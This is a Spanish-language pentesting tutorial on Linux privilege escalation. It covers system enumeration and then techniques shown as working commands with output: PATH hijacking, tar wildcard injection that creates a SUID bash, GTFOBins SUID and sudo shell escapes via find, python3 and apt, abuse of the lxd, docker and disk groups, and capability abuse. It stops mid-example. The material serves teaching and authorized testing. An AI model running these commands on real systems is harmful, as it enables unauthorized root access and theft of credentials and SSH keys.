
# 1. Introducción 

**¿Qué es la Escalada de Privilegios?**

La escalada de privilegios es el proceso mediante el cual un usuario o proceso obtiene un nivel de acceso más alto del que se le otorgó originalmente. En el contexto de un pentest, esto significa pasar de un usuario con bajos privilegios a obtener control total sobre el sistema, generalmente alcanzando acceso `root`.

##### **Tipos de Escalada de Privilegios**

* A. **Escalada de Privilegios Vertical**

La escalada de privilegios vertical ocurre cuando un usuario se mueve **hacia arriba** en la jerarquía de permisos del sistema, obteniendo un nivel de acceso más alto del que tenía asignado originalmente. El objetivo más común es escalar de un usuario estándar a `root`.

**Ejemplo:** Un usuario con bajos privilegios explota un binario SUID2 mal configurado para ejecutar comandos como `root`.

* B.**Escalada de Privilegios Horizontal**

La escalada de privilegios horizontal ocurre cuando un usuario obtiene acceso a **otra cuenta con el mismo nivel de privilegio**. Aunque no se obtienen permisos adicionales, esto puede exponer datos sensibles de otros usuarios o servir como trampolín hacia una escalada vertical.

**Ejemplo:** Un usuario accede al directorio home de otro usuario debido a permisos de archivo débiles.


##### Linux y el Modelo de Permisos 

Linux es un sistema operativo basado en privilegios. Cada archivo, proceso y servicio pertenece a un usuario y a un grupo, y cada uno tiene permisos definidos que controlan quién puede leer, escribir o ejecutar sobre él.

En la cima de esta jerarquía se encuentra **`root`** — el superusuario. A diferencia de cualquier otro usuario, `root` tiene acceso sin restricciones a todo el sistema. Ningún permiso, ninguna restricción, ningún límite se le aplica. Piensa en `root` como el rey de un imperio: una vez que emite una orden, nada puede detenerlo.

Este modelo de permisos, aunque poderoso, puede convertirse en el mejor aliado de un atacante cuando está mal configurado. Algunas de las debilidades más comunes que conducen a la escalada de privilegios incluyen:

- **Permisos de archivo débiles** — Acceso de escritura o lectura a archivos críticos del sistema como `/etc/shadow`, que almacena los hashes de contraseñas.
- **Cron Jobs mal configurados** — Scripts o binarios escribibles ejecutados por `root` o por un grupo propiedad de `root` mediante tareas programadas.
- **Binarios SUID / SGID** — Ejecutables que corren con los privilegios de su propietario o grupo, sin importar quién los ejecute.
- **Malas configuraciones de Sudo** — Binarios o comandos permitidos vía `sudo` que pueden ser abusados para escapar hacia una shell root.
- **Vulnerabilidades del kernel** — Versiones de kernel desactualizadas con CVEs conocidos que pueden explotarse localmente.
- **Path Hijacking** — Manipular la variable `$PATH` para ejecutar un binario malicioso en lugar de uno legítimo.


### 2. Enumeración

##### ¿Qué estamos buscando?

Antes de intentar cualquier técnica de escalada de privilegios, primero debemos **enumerar el sistema**. La enumeración es el proceso de recopilar la mayor cantidad de información posible sobre el objetivo, buscando malas configuraciones, vulnerabilidades explotables, permisos débiles y detalles valiosos sobre usuarios, grupos y versiones de software — cualquier cosa que nos permita pasar de un usuario con bajos privilegios a `root`.

La regla de oro es simple: **cuanto más enumeres, más superficie de ataque encontrarás.**

**Versión del Sistema Operativo**

Conocer la distribución de Linux nos da una idea clara de qué herramientas pueden estar disponibles en el sistema. También nos permite identificar la versión exacta del sistema operativo, que puede estar afectada por **exploits conocidos y públicos** que podemos aprovechar para escalar privilegios.


```bash
cat /etc/os-release
cat /etc/issue
lsb_release -a
```

<img src="/budahacksecurity/uploads/md_images/privL/privL.png" style="max-width:100%; border-radius:8px;">

**Versión del Kernel**

Al igual que con la versión del sistema operativo, podemos encontrar **exploits conocidos dirigidos a versiones específicas del kernel** con vulnerabilidades de escalada de privilegios. Sin embargo, los exploits de kernel pueden causar una inestabilidad grave del sistema — incluso un cuelgue completo. Ten mucho cuidado al ejecutar un exploit de kernel contra un sistema en producción, y asegúrate de entender completamente el exploit y sus posibles consecuencias antes de ejecutarlo.

```bash
uname -r
uname -a
cat /proc/version
```

<img src="/budahacksecurity/uploads/md_images/privL/privL2.png" style="max-width:100%; border-radius:8px;">

**Servicios en Ejecución**

Conocer qué servicios se están ejecutando en el sistema es crítico — especialmente aquellos que corren como `root`. Un servicio mal configurado o vulnerable ejecutándose con privilegios de root puede llevar fácilmente a un compromiso total del sistema, ya que muchos servicios han tenido fallos conocidos descubiertos con el tiempo, con exploits de prueba de concepto (PoC) públicos disponibles.

```bash
ps aux
ps aux | grep root
systemctl list-units --type=service
```

**PATH**

Revisar la variable `PATH` es esencial. En Linux, `PATH` define los directorios donde el sistema busca programas ejecutables. Las malas configuraciones en `PATH` pueden aprovecharse para escalar privilegios mediante una técnica conocida como **PATH Hijacking**, donde un binario malicioso reemplaza a uno legítimo al colocarse en un directorio con mayor prioridad dentro del path.

```bash
echo $PATH
```

**Variables de Entorno (env)**

También debemos prestar atención a las variables de entorno del sistema. Si tenemos suerte, podemos encontrar información sensible como hashes de contraseñas, credenciales en texto plano, claves de API u otros datos valiosos que puedan ayudar en la escalada de privilegios.

```bash
env
cat /proc/self/environ
```

**Información de CPU**

Podemos recopilar información adicional sobre el host, incluyendo el tipo y la versión de la CPU, lo cual puede ser útil para identificar exploits específicos de arquitectura.

```bash
lscpu
cat /proc/cpuinfo
```

**Defensas**

También debemos enumerar si el sistema cuenta con algún mecanismo defensivo y recopilar la mayor cantidad de información posible sobre ellos. En algunos casos no tendremos permiso para leer sus configuraciones, pero simplemente saber qué protecciones existen — si es que hay alguna — puede ahorrarnos tiempo al evitar técnicas que probablemente fallen o disparen alertas. Algunas cosas a buscar incluyen:

- Exec Shield
- Iptables
- AppArmor
- SELinux
- Fail2ban
- Snort
- Uncomplicated Firewall (UFW)

```bash
cat /etc/apparmor.status 2>/dev/null
cat /etc/iptables/rules.v4 2>/dev/null
ufw status 2>/dev/null
sestatus 2>/dev/null
```


**Discos y Unidades**

Enumerar los discos del sistema con `lsblk` nos permite recopilar información sobre dispositivos de bloque como discos duros, unidades USB, unidades ópticas y más. Si descubrimos una unidad adicional o un sistema de archivos sin montar que podamos montar, podríamos encontrar archivos sensibles, contraseñas o backups que puedan aprovecharse para la escalada de privilegios.

El comando `lpstat` se puede usar para encontrar información sobre cualquier impresora conectada al sistema. Si hay trabajos de impresión activos o en cola, podríamos acceder a información sensible dentro de ellos.

También deberíamos revisar tanto las unidades montadas como las no montadas. ¿Podemos montar una unidad no montada y obtener acceso a datos sensibles? También podemos buscar en `/etc/fstab` palabras clave comunes como `password`, `username` o `credential` para encontrar credenciales embebidas para unidades montadas.

```bash
lsblk
cat /etc/fstab
lpstat
df -h
mount
```

**Tabla de Rutas**

Podemos revisar la tabla de rutas para descubrir qué otras redes son alcanzables desde el host comprometido — útil para hacer pivoting.

```bash
route
ip route
netstat -rn
```


**Usuarios — `/etc/passwd`**

Para enumerar los usuarios del sistema, podemos leer el archivo `/etc/passwd`. Este archivo puede ser leído por cualquier usuario, ya que solo almacena información pública de los usuarios. Cada entrada sigue un formato estructurado que proporciona:

1. Nombre de usuario
2. Marcador de contraseña (`x`)
3. ID de usuario (UID)
4. ID de grupo (GID)
5. Información / comentario del usuario
6. Directorio home
7. Shell de login

Sin embargo, `/etc/shadow` — que contiene los hashes reales de las contraseñas — solo puede ser leído por `root` o con privilegios de `sudo`. Si logramos leer ambos archivos y combinarlos, los hashes pueden crackearse **fuera de línea** en nuestra propia máquina.

```bash
cat /etc/passwd
cat /etc/shadow
```


**Grupos — `/etc/group`**

El archivo `/etc/group` lista todos los grupos del sistema. Al revisarlo, podemos identificar si nuestro usuario actual pertenece a algún grupo interesante que pueda ser abusado para escalar privilegios — como `docker`, `disk`, `lxd` o `sudo`.

```bash
cat /etc/group
id
groups
```


**Archivos y Directorios Ocultos**

Deberíamos buscar archivos y carpetas ocultas en todo el sistema. Podríamos encontrar archivos que contengan contraseñas antiguas, carpetas con información sensible o archivos de configuración dejados por administradores. También deberíamos revisar directorios temporales como `/tmp` y `/var/tmp`, que son escribibles por cualquier usuario y a veces contienen artefactos valiosos.

```bash
find / -name ".*" -type f 2>/dev/null
find / -name ".*" -type d 2>/dev/null
ls -la /tmp
ls -la /var/tmp
```

Estos son solo algunos de los muchos elementos que podemos enumerar en un sistema Linux. La superficie de ataque es amplia, y cuanto más exhaustivamente enumeremos, mayores serán nuestras posibilidades de encontrar un camino hacia `root`.

**Configuración de Red**

Podemos enumerar las interfaces de red para identificar oportunidades de **pivotear hacia otra red** o movernos **lateralmente** dentro de la actual.

```bash
ip -c a
ifconfig
```

Revisar el archivo `/etc/hosts` también puede proporcionar información valiosa sobre configuraciones internas, como subdominios, nombres de host internos y rangos de red privados.

```bash
cat /etc/hosts
```

**Historial de Inicios de Sesión**

Revisar el historial de inicio de sesión de cada usuario puede darnos una idea de qué tan activamente se usa el sistema. Cuanto más activo sea un sistema, más probable es que haya acumulado malas configuraciones con el tiempo — y más pistas para que sigamos.

```bash
lastlog
```

También podemos revisar qué usuarios están conectados actualmente al sistema junto a nosotros:

```bash
who
finger
```

**Historial de Comandos**

Revisar el historial de bash puede proporcionar información extremadamente útil, ya que almacena todos los comandos ejecutados previamente por el usuario en su última sesión. También deberíamos buscar cualquier archivo de historial dejado en el sistema.

```bash
history
find / -type f \( -name *_hist -o -name *_history \) -exec ls -l {} \; 2>/dev/null
```


**Cron Jobs**

Los cron jobs son el equivalente en Linux a las tareas programadas de Windows — se ejecutan automáticamente en intervalos definidos según el usuario y la configuración. Podríamos encontrar un script ejecutado como `root` sobre el cual tengamos permisos de escritura, permitiéndonos inyectar una reverse shell y escalar privilegios.

```bash
ls -la /etc/cron.*
crontab -l
cat /etc/crontab
```

**Enumeración de Servicios**

Revisar los servicios instalados siempre es una buena práctica, ya que el sistema podría estar ejecutando software desactualizado con vulnerabilidades conocidas que pueden explotarse para escalar privilegios.

```bash
apt list --installed | tr "/" " " | cut -d" " -f1,3 | sed 's/[0-9]://g' | tee -a installed_pkgs.list
```

**Versión de Sudo**

Verificar la versión instalada de `sudo` siempre vale la pena. Ciertas versiones contienen exploits conocidos que pueden aprovecharse para escalar directamente a `root`.

```bash
sudo -V
```


**Binarios del Sistema**

Revisar los binarios del sistema puede ayudarnos a identificar ejecutables inusuales o personalizados que puedan estar mal configurados o ser vulnerables.

```bash
ls -l /bin /usr/bin/ /usr/sbin/
```

**strace**

La herramienta `strace` nos permite diagnosticar sistemas operativos basados en Linux **rastreando y analizando llamadas al sistema y el procesamiento de señales**. Puede revelar información sensible como credenciales, rutas de archivos y operaciones internas de procesos en ejecución.

```bash
strace -p <PID>
strace -f <command>
```

**Archivos de Configuración**

En la mayoría de los casos, los usuarios normales pueden leer los archivos de configuración de un sistema Linux. Estos archivos ofrecen información sobre cómo operan los servicios, lo que nos ayuda a entender cómo abusar de ellos para nuestros propósitos. También pueden contener información sensible como **credenciales, claves y rutas** hacia archivos o directorios a los que no podemos acceder directamente.

```bash
find / -type f \( -name *.conf -o -name *.config \) -exec ls -l {} \; 2>/dev/null
```

Lo mismo aplica para los scripts — revisar los shell scripts a lo largo del sistema puede revelar lógica de automatización, credenciales o tareas que se ejecutan con privilegios elevados.

```bash
find / -type f -name "*.sh" 2>/dev/null | grep -v "src\|snap\|share"
```

**Procesos en Ejecución**

Revisar la lista de procesos en ejecución puede proporcionar información valiosa sobre qué scripts o binarios están activamente en uso y — lo más importante — bajo qué usuario se están ejecutando.

```bash
ps aux
```

**Búsqueda de Credenciales** 

Es importante anotar cualquier credencial encontrada mientras enumeramos un sistema. Estas pueden aparecer en archivos de configuración (`.conf`, `.config`, `.xml`), shell scripts, archivos de historial de bash, backups (`.bak`), archivos de bases de datos, archivos de texto plano, y más.

El directorio `/var` almacena el web root de cualquier servidor web que se ejecute en el host. Puede contener credenciales de bases de datos u otros tipos de credenciales que podamos aprovechar para obtener más acceso. Un ejemplo común son las credenciales de base de datos MySQL encontradas dentro de los archivos de configuración de WordPress:

```bash
grep 'DB_USER\|DB_PASSWORD' wp-config.php

find / ! -path "*/proc/*" -iname "*config*" -type f 2>/dev/null
```

**Claves SSH**

Enumerar las claves SSH privadas de los usuarios es sumamente valioso, ya que nos permiten autenticarnos sin necesidad de conocer la contraseña del usuario. Cada vez que encontremos claves SSH, siempre revisa el archivo `known_hosts` — contiene una lista de claves públicas de todos los hosts a los que el usuario se ha conectado previamente, lo cual puede revelar objetivos adicionales en la red.

```bash
ls ~/.ssh
cat ~/.ssh/id_rsa
cat ~/.ssh/known_hosts
```

# 3. Técnicas
##### PATH Hijacking

`PATH` es una variable de entorno que especifica el conjunto de directorios donde el sistema busca comandos ejecutables. Por ejemplo, cuando ejecutamos un comando como `ls`, el sistema recorre cada directorio listado en `PATH` hasta encontrar el binario.

```bash
echo $PATH
# /usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
```

**¿Cómo funciona el PATH Hijacking?**

Si podemos modificar el `PATH` del usuario agregando `.` (el directorio de trabajo actual) al principio, el sistema buscará ejecutables en el directorio actual **antes** de revisar los directorios estándar del sistema.

Si un script o binario privilegiado llama a otro comando **sin usar su ruta absoluta**, podemos crear un script malicioso con el mismo nombre en nuestro directorio actual. Si tenemos permisos de `sudo` para ejecutar ese binario, nuestro script malicioso se ejecutará como `root` en su lugar.

**Enumeración**

```
sudo -l
```

<img src="/budahacksecurity/uploads/md_images/privL/privL6.png" style="max-width:100%; border-radius:8px;">


**Verificar el PATH actual**

```bash
echo $PATH
```

<img src="/budahacksecurity/uploads/md_images/privL/privL3.png" style="max-width:100%; border-radius:8px;">

 
**Agregar el directorio actual al inicio del PATH**

```
export PATH=.:$PATH
```

 **Verificar**
 
```
echo $PATH
.:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
```

<img src="/budahacksecurity/uploads/md_images/privL/privL4.png" style="max-width:100%; border-radius:8px;">


**Ejemplo:** Si un binario invocado por `sudo` internamente ejecuta `ls` sin su ruta absoluta (`/bin/ls`), podemos secuestrarlo:

```bash
# Create malicious script named "ls"
echo '/bin/bash -i' > ls
chmod +x ls

# Execute the vulnerable binary with sudo
sudo /usr/local/bin/vuln_binary
# Root shell obtained!
```

<img src="/budahacksecurity/uploads/md_images/privL/privL5.png" style="max-width:100%; border-radius:8px;">


##### Wildcard Abuse

**¿Qué es Wildcard Abuse?**

Wildcard Abuse es una técnica de escalada de privilegios que aprovecha la forma en que la shell de Linux procesa caracteres especiales — en particular el asterisco (`*`) — antes de pasarlos a un comando. Cuando un script privilegiado o un cron job usa un wildcard sin el manejo adecuado, un atacante puede crear archivos con nombres que la shell interpreta como **flags u opciones de línea de comandos**, inyectando argumentos maliciosos en el comando privilegiado.

El concepto clave es que **la shell expande el wildcard antes de que el comando lo vea** — lo que significa que el comando nunca sabe la diferencia entre un nombre de archivo real y un flag.

**¿Qué comandos son comúnmente vulnerables?**

| Comando | Opción Abusable       | Efecto                                              |
| ------- | --------------------- | --------------------------------------------------- |
| `tar`   | `--checkpoint-action` | Ejecuta comandos arbitrarios en los checkpoints          |
| `chown` | `--reference`         | Cambia la propiedad basándose en un archivo controlado por el atacante |
| `chmod` | `--reference`         | Copia los permisos de un archivo controlado por el atacante    |
| `rsync` | `--rsh`               | Ejecuta comandos arbitrarios durante la sincronización             |
Mientras monitoreamos tareas programadas, descubrimos un cron job ejecutándose como `root` (UID=0) que crea un backup cada minuto usando un wildcard:

```bash
2026/04/17 00:44:01 CMD: UID=0 PID=169 | /bin/sh -c cd /opt/backup && tar -cf /tmp/backup.tar *
```

<img src="/budahacksecurity/uploads/md_images/privL/privL7.png" style="max-width:100%; border-radius:8px;">

Podemos ver que el comando usa el wildcard `*` — podemos abusar del flag `--checkpoint` para inyectar un comando malicioso.

**Paso 1** — Verificar permisos de escritura sobre el directorio de backup:

```bash
buda@3262968e7b7d:~$ ls -ld /opt/backup/
drwxrwxrwx 2 root root 4096 Apr 16 21:53 /opt/backup/
```

El directorio tiene permisos `rwxrwxrwx`, lo que significa que **todos los usuarios del sistema tienen acceso de lectura, escritura y ejecución** — no solo root.

**Paso 2** — Crear el script malicioso e inyectar los flags de checkpoint:


```bash
buda@3262968e7b7d:~$ cd /opt/backup
buda@3262968e7b7d:/opt/backup$ echo "cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash" > shell.sh
buda@3262968e7b7d:/opt/backup$ chmod +x shell.sh
buda@3262968e7b7d:/opt/backup$ touch -- "--checkpoint=1"
buda@3262968e7b7d:/opt/backup$ touch -- "--checkpoint-action=exec=sh shell.sh"
```

**Paso 3** — Esperar a que se ejecute el cron job. Después de un minuto, verificar que el binario SUID fue creado en `/tmp`:

```bash
ls -l /tmp/rootbash

 -rwsr-sr-x 1 root root ... /tmp/rootbash
```

El flag `s` confirma que el bit SUID está activo. Ejecutarlo para obtener una shell root:

```bash
/tmp/rootbash -p
```

<img src="/budahacksecurity/uploads/md_images/privL/privL8.png" style="max-width:100%; border-radius:8px;">


##### Permisos

En un sistema operativo Linux, la propiedad de archivos y directorios se basa en el `uid` (user-id) y `gid` (group-id) por defecto del usuario que los creó. Lo mismo aplica para los procesos — cuando un proceso arranca, se ejecuta con el `user-id` y `group-id` del usuario que lo lanzó, junto con sus privilegios correspondientes. Este comportamiento puede modificarse mediante el uso de **permisos especiales**.

Para una comprensión más profunda de cómo funcionan los permisos de archivos en Linux — incluyendo SETUID, SETGID y el Sticky Bit — recomiendo leer el siguiente artículo:

 [Linux File Permissions: Understanding SETUID, SETGID, and the Sticky Bit — CBT Nuggets](https://www.cbtnuggets.com/blog/technology/system-admin/linux-file-permissions-understanding-setuid-setgid-and-the-sticky-bit)
###### SETUID

`setuid` (Set User ID upon Execution) permite a un usuario ejecutar un programa o script con los permisos de otro usuario — típicamente con privilegios elevados. Cuando está activado, aparece como una `s` en la posición de ejecución del propietario dentro de los permisos del archivo.

```bash
find / -user root -perm -4000 -exec ls -ldb {} \; 2>/dev/null
```

<img src="/budahacksecurity/uploads/md_images/privL/privL9.png" style="max-width:100%; border-radius:8px;">


Podríamos realizar ingeniería inversa sobre un binario con el bit SETUID activado, identificar una vulnerabilidad y explotarla para escalar privilegios.
###### SETGID

`setgid` (Set Group ID) otorga permiso para ejecutar binarios como si fuéramos parte del grupo del creador. Estos archivos pueden abusarse de la misma manera que los binarios SETUID.

```bash
find / -user root -perm -2000 -type f -exec ls -ldb {} \; 2>/dev/null
```

<img src="/budahacksecurity/uploads/md_images/privL/privL10.png" style="max-width:100%; border-radius:8px;">


##### GTFOBins

**GTFOBins** es una lista curada de binarios y scripts de Unix que pueden ser explotados por un atacante para eludir restricciones de seguridad en sistemas mal configurados. Es una referencia esencial durante la escalada de privilegios, ya que documenta exactamente cómo binarios legítimos del sistema — como `vim`, `find`, `python`, `tar`, `wget`, y muchos otros — pueden ser abusados cuando tienen el bit SETUID activado, están permitidos vía `sudo`, o tienen capabilities especiales asignadas.

El sitio web se encuentra en: [https://gtfobins.github.io](https://gtfobins.github.io)

Mientras enumeramos binarios SETUID, descubrimos `/usr/bin/sys-check`. Para analizarlo, usamos `strings` para inspeccionar texto legible dentro del binario y confirmar su verdadera identidad:

```bash
strings /usr/bin/sys-check | grep -i "find"

GNU findutils
bug-findutils@gnu.org
GNU_FINDUTILS_FD_LEAK_CHECK
find
FIND_BLOCK_SIZE
findutils-default

```

Esto confirma que `/usr/bin/sys-check` es una copia de `find`. Buscamos `find` en **GTFOBins** dentro de la categoría SUID y ejecutamos el script proporcionado:

```bash
/usr/bin/sys-check . -exec /bin/bash -p \; -quit
```

El flag `-p` preserva el ID de usuario efectivo, otorgándonos una shell root.

<img src="/budahacksecurity/uploads/md_images/privL/privL11.png" style="max-width:100%; border-radius:8px;">


GTFOBins organiza cada binario por categoría de explotación:

|Categoría|Descripción|
|---|---|
|`sudo`|Abusable cuando está permitido en sudoers|
|`suid`|Abusable cuando el bit SETUID está activo|
|`capabilities`|Abusable cuando se asignan capabilities especiales|
|`shell`|Puede generar una shell interactiva|
|`file read/write`|Puede leer o escribir archivos arbitrarios|

##### Sudo Abuse 

**¿Qué es Sudo?**

`sudo` (Super User Do) permite a un usuario ejecutar un binario o comando con los privilegios de otro usuario — típicamente `root`. Los privilegios de sudo pueden otorgarse a cualquier cuenta del sistema, haciendo que las malas configuraciones en su setup sean uno de los vectores más peligrosos y comúnmente explotados para la escalada de privilegios.

Para ver nuestros permisos actuales de sudo:

```bash
sudo -l
```

En muchos casos, este comando pedirá una contraseña, ya que el archivo de configuración `visudo` no incluye la directiva `NOPASSWD`. Sin embargo, si la incluye, podemos ejecutar los binarios permitidos sin ninguna contraseña.

##### Ejemplo Práctico

Ejecutar `sudo -l` revela los siguientes permisos:

```bash
User buda may run the following commands on target:
    (ALL : root) /usr/bin/python3
    (ALL : ALL) NOPASSWD: /usr/bin/apt
```

- **(ALL : root)** — El usuario puede ejecutar `/usr/bin/python3` específicamente con privilegios de **root**.
- **(ALL : ALL) NOPASSWD** — El usuario puede ejecutar `/usr/bin/apt` con los privilegios de cualquier usuario del sistema **sin que se le pida contraseña**.

Vamos a abusar de ambos binarios encontrados en `sudo -l`.
##### Explotando python3

Buscamos `python3` en **GTFOBins** dentro de la categoría sudo y ejecutamos el script proporcionado:

```bash
sudo python3 -c 'import os; os.execl("/bin/sh", "sh")'
```

Dado que `/usr/bin/python3` **no** tiene la directiva `NOPASSWD` en `visudo`, el sistema nos pide una contraseña. Después de ingresarla, obtenemos una shell root.

<img src="/budahacksecurity/uploads/md_images/privL/privL12.png" style="max-width:100%; border-radius:8px;">


##### Explotando apt

```bash
sudo apt update -o APT::Update::Pre-Invoke::=/bin/sh
```

En este caso, el sistema **no** pide contraseña, ya que `/usr/bin/apt` tiene configurada la directiva `NOPASSWD` — permitiéndonos ejecutar el comando y obtener una shell root sin ninguna credencial.

<img src="/budahacksecurity/uploads/md_images/privL/privL13.png" style="max-width:100%; border-radius:8px;">


##### ¿Por qué esto es peligroso?

Esta es la técnica de escalada de privilegios **más simple y efectiva**. Una sola mala configuración — colocar un binario explotable en el archivo sudoers — es suficiente para que un atacante obtenga control total del sistema. Cualquier binario listado en **GTFOBins** que aparezca en los permisos de sudo es un camino directo a root.



#### Grupos Privilegiados

##### Conceptos Fundamentales

###### LXC / LXD

- **LXC (Linux Containers)** — El motor de bajo nivel. Utiliza tecnologías del kernel (namespaces y cgroups) para aislar procesos y recursos, permitiendo que sistemas operativos completos se ejecuten de forma ligera.
- **LXD (Linux Container Daemon)** — El gestor de alto nivel. Actúa como una capa de software que simplifica la administración de LXC mediante una API y una interfaz de línea de comandos sencilla.

##### El Grupo `lxd`

El grupo `lxd` se considera equivalente a `root`. Debido a que el daemon de LXD requiere privilegios de superusuario para gestionar el kernel, cualquier usuario que pertenezca a este grupo puede indicarle al daemon que cree contenedores sin restricciones de seguridad.

**Paso 1** — Verificar la pertenencia al grupo:

```bash
id 

uid=1001(buda) gid=1001(buda) groups=1001(buda),110(lxd)
```

**Paso 2** — Listar las imágenes disponibles (se prefiere Alpine por su pequeño tamaño):

```bash
lxc image list
```

**Paso 3** — Crear un contenedor privilegiado con las capas de seguridad deshabilitadas:

```bash
lxc init alpine mi-contenedor -c security.privileged=true
```

**Paso 4** — Montar el sistema de archivos del host dentro del contenedor:

```bash
lxc config device add mi-contenedor dispositivo-critico disk source=/ path=/mnt/root recursive=true
```

**Paso 5** — Iniciar el contenedor y acceder a él:

```bash
lxc start mi-contenedor
lxc exec mi-contenedor /bin/sh
```

Una vez dentro, tenemos acceso completo de lectura/escritura al sistema de archivos del host a través de `/mnt/root`. Desde aquí podemos:

- Eliminar o cambiar contraseñas en `/mnt/root/etc/shadow`
- Agregar claves SSH en `/mnt/root/root/.ssh/authorized_keys`
- Asignar permisos SUID a binarios del sistema

##### El Grupo `docker`

Agregar a un usuario al grupo `docker` es esencialmente equivalente a otorgarle acceso a nivel root al sistema de archivos sin requerir contraseña. Los miembros del grupo `docker` pueden levantar nuevos contenedores y montar directorios sensibles del host dentro de ellos.


```bash
docker run -v /root:/mnt -it ubuntu
```

Este comando crea una nueva instancia de Docker con el directorio `/root` del host montado como volumen. Una vez dentro del contenedor, podemos explorar el directorio montado y obtener o agregar claves SSH para el usuario root. La misma técnica aplica para otros directorios como `/etc`, que puede usarse para obtener `/etc/shadow` y crackear contraseñas fuera de línea, o para agregar un usuario privilegiado.

##### El Grupo `disk`

Los usuarios dentro del grupo `disk` tienen acceso completo a cualquier dispositivo listado bajo `/dev`, como `/dev/sda1` — típicamente el dispositivo principal usado por el sistema operativo. Un atacante con estos privilegios puede usar `debugfs` para acceder a todo el sistema de archivos con privilegios de nivel root, recuperando claves SSH, credenciales, o agregando usuarios.

```bash
debugfs /dev/sda1
```


##### El Grupo `adm`

Los miembros del grupo `adm` pueden leer todos los logs almacenados en `/var/log`. Aunque esto no otorga acceso root directamente, puede aprovecharse para recopilar datos sensibles almacenados en archivos de log o para enumerar acciones de usuarios y cron jobs en ejecución.

```bash
uid=1001(buda) gid=1001(buda) groups=1001(buda),4(adm)
```

Observa cómo el usuario `secaudit` pertenece al grupo `adm` — dándole acceso de lectura a todos los logs del sistema sin ser root.


##### Capabilities

Las capabilities de Linux son una forma de otorgar permisos específicos a programas sin convertirlos en `root`. Esto permite que un programa realice únicamente ciertas acciones importantes, en lugar de tener acceso total al sistema. Esto hace que el sistema sea más seguro que el modelo UNIX tradicional, donde un programa tenía todos los privilegios o ninguno.

Aunque las capabilities de Linux mejoran la seguridad, también pueden explotarse para escalar privilegios si están mal configuradas. Una vulnerabilidad común ocurre cuando se asignan capabilities peligrosas a programas que pueden ser ejecutados por usuarios normales, permitiéndoles realizar acciones con más privilegios de los que deberían tener. Otra situación es el uso excesivo de capabilities, donde un programa recibe más permisos de los necesarios, aumentando el riesgo de explotación.


**Analogía**

Podemos entender las capabilities de Linux mediante una analogía:

- El sistema operativo es como un **castillo** 
- El usuario **root** es el **rey**, quien tiene todo el poder
- Un **usuario normal** es un **visitante**, que apenas puede hacer algo
- Los **programas** son como **sirvientes**
- Y las **capabilities** son **llaves**

En el viejo modelo UNIX, si un programa necesitaba realizar una tarea privilegiada, tenía que tener todo el poder del rey (root). Esto era peligroso, porque se le otorgaba demasiado poder a un programa solo para realizar una tarea pequeña.

Linux mejora esto introduciendo las capabilities. En lugar de otorgar el poder completo, se entregan **llaves específicas** a cada programa, permitiéndole realizar solo ciertas acciones. Sin embargo, aquí es donde entra el pentester — si un usuario logra abusar de un programa que posee una de estas llaves, puede aprovechar esos privilegios para realizar acciones más avanzadas, incluyendo la escalada de privilegios.


**¿Cómo asignar una capability?**

Para asignar una capability a un programa usamos el comando `setcap`:

```bash
sudo setcap cap_dac_override=+ep /usr/bin/python3.12
```

Esto otorga la capability `cap_dac_override` a `/usr/bin/python3.12`, permitiéndole eludir los permisos normales de archivos.

**Valores usados con `setcap`**

|Valor|Descripción|
|---|---|
|`=`|Limpia o redefine la capability, eliminando cualquier otra que existiera previamente|
|`+ep`|Agrega los flags effective y permitted sin modificar los demás|
|`=ep`|Establece exactamente esos flags, eliminando cualquier otro preexistente|
|`+ei`|Permite que los procesos hijos hereden la capability|
|`+p`|Asigna la capability sin activarla completamente|

Ejemplo común:

```bash
sudo setcap cap_net_bind_service=+ep /usr/bin/python3.12
```



**Capabilities Peligrosas**

Algunas capabilities son especialmente críticas. Si se asignan incorrectamente, pueden usarse para escalar privilegios o acceder a información sensible:

|Capability|Descripción|
|---|---|
|`cap_sys_admin`|Permite realizar acciones administrativas privilegiadas, como modificar archivos del sistema o cambiar configuraciones|
|`cap_sys_chroot`|Permite usar la llamada al sistema `chroot()`, cambiando el directorio raíz aparente del proceso. Puede usarse para escapar de entornos enjaulados si no se combina con otras restricciones|
|`cap_sys_ptrace`|Permite inspeccionar y modificar otros procesos, accediendo a información sensible|
|`cap_sys_nice`|Permite cambiar la prioridad de procesos, afectando el uso de recursos del sistema|
|`cap_sys_time`|Permite modificar el reloj del sistema, lo cual puede alterar logs y comportamientos|
|`cap_sys_resource`|Permite modificar los límites de recursos del sistema, como memoria o archivos abiertos|
|`cap_sys_module`|Permite cargar o descargar módulos del kernel, afectando directamente al sistema operativo|
|`cap_net_bind_service`|Permite usar puertos de red restringidos como el 80 o el 443|

> ⚠️ Estas capabilities solo deberían asignarse cuando sea estrictamente necesario. Un uso incorrecto puede convertirlas en un vector de escalada de privilegios.



**Capabilities Usadas en Escalada de Privilegios**

|Capability|Descripción|
|---|---|
|`cap_setuid`|Permite cambiar el ID de usuario, incluyendo root|
|`cap_setgid`|Permite cambiar el grupo|
|`cap_sys_admin`|Proporciona un control amplio del sistema|
|`cap_dac_override`|Permite acceder y modificar archivos protegidos eludiendo los permisos|
|`cap_dac_read_search`|Permite leer cualquier archivo o directorio eludiendo los permisos — útil para leer `/etc/shadow` directamente sin modificar nada|

**Enumeración de Capabilities**

Para identificar programas con capabilities asignadas, podemos usar `find`, `getcap` y `capsh`.

**Usando `find` con `getcap`:**

```bash
buda@f9d98d1245a5:~$ find /usr/bin /usr/sbin /usr/local/bin /usr/local/sbin -type f -exec getcap {} \;

/usr/bin/python3.12 cap_dac_override=eip
```

**Usando `getcap` de forma recursiva:**

```bash
buda@f9d98d1245a5:~$ getcap -r / 2>/dev/null

/usr/bin/python3.12 cap_dac_override=eip
```

**Ver las capabilities del proceso actual:**

```bash
capsh --print
```

**Ver las capabilities de un proceso específico:**

```bash
cat /proc/<PID>/status | grep Cap
```


**Explotación**

Obtuvimos el siguiente binario con una capability asignada:

```bash
/usr/bin/python3.12 cap_dac_override=eip
```

Esto significa:

- `/usr/bin/python3.12` tiene la capability `cap_dac_override`
- `eip` indica:
    - `e` → effective (efectivo)
    - `i` → inheritable (heredable)
    - `p` → permitted (permitido)

La capability `cap_dac_override` permite eludir los permisos de archivo, haciendo posible acceder y modificar archivos protegidos del sistema como `/etc/passwd`, `/etc/shadow` o `sudoers`.

Primero verificamos el estado actual del usuario root:

```bash
buda@f9d98d1245a5:~$ cat /etc/passwd | grep "root"
root:x:0:0:root:/root:/bin/bash
```

